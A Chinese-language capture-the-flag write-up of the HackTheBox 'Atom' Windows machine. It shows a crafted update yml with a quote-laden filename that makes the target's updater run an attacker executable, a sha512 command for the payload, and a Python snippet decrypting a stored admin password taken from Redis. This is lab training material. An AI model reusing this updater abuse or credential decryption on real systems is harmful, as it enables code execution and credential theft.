---
title: "HTB · Atom"
published: 2024-10-11T14:21:00.000+00:00
description: "从端口开放情况来看，值得关注的点有：smb、redis、5985、80、443 先看smb: 这里的内容，似乎在说，把程序放在这个目录，会自动运行： 创建者Pages 看看redis呢： 好像不行，没有未授权： web方面，443和80页面"
category: "HTB"
tags: ["Windows"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 获取立足点

从端口开放情况来看，值得关注的点有：smb、redis、5985、80、443

先看smb:

![](./img-04.webp)

这里的内容，似乎在说，把程序放在这个目录，会自动运行：

![](./img-05.webp)

创建者Pages

![](./img-06.webp)

看看redis呢：

好像不行，没有未授权：

![](./img-07.webp)

web方面，443和80页面一样：

发现文件，下载：

![](./img-08.webp)

smb确实有写入权限：

![](./img-09.webp)

程序看起来没有什么特别的，逆向看看把：

好像没逆向出来，有点尴尬：

![](./img-10.webp)

抓包看看了：

发现dns查询，添加hosts抓取tun0：

![](./img-11.webp)

然后大概了解一下，程序通过访问目标上的yml文件，然后根据yml文件的内容，来尝试更新软件，然后结合刚刚PDF的内容，我们可以上传一个yml文件，指向我们的exe程序，就可以尝试getshell了：

计算一下值：

sha512sum "8'889.exe" | cut -d ' ' -f1 | xxd -r -p | base64 -w0

jJ7y5xvMF62HF3VmIQOFMpTogFyyYLl04zditACTK5L0j9CMQRHaC7OuI0mWeRI09tE0zOMTKienCmBNJqn+fA==

![](./img-12.webp)

yml文件内容如下：

```
version: 1.0.1
files:
 - url: 8'889.exe
   sha512: jJ7y5xvMF62HF3VmIQOFMpTogFyyYLl04zditACTK5L0j9CMQRHaC7OuI0mWeRI09tE0zOMTKienCmBNJqn+fA==
   size: 73802
path: 8'889.exe
sha512: jJ7y5xvMF62HF3VmIQOFMpTogFyyYLl04zditACTK5L0j9CMQRHaC7OuI0mWeRI09tE0zOMTKienCmBNJqn+fA==
```

上传上去：

![](./img-13.webp)

运行程序，稍等一会儿：

![](./img-14.webp)

## 提权

看起来不像是很容易提权的样子：

![](./img-15.webp)

winpess也没有什么有效的内容：

![](./img-16.webp)

只能接着信息收集了：

读取redis密码：

![](./img-17.webp)

可以登录：

![](./img-18.webp)

发现密码，这是[https://www.exploit-db.com/exploits/49409](https://www.exploit-db.com/exploits/49409)进行解密：

![](./img-19.webp)

[kidvscat_admin_@123](http://kidvscat_admin_@123)

```
>>> import base64
>>> from des import *
>>> hash = base64.b64decode('Odh7N3L9aVQ8/srdZgG2hIR0SSJoJKGi'.encode('utf-8'))
>>> key = DesKey(b"7ly6UznJ")
>>> print(key.decrypt(hash,initial=b"XuVUm5fR",padding=True).decode('utf-8'))
kidvscat_admin_@123
```

![](./img-20.webp)

![](./img-21.webp)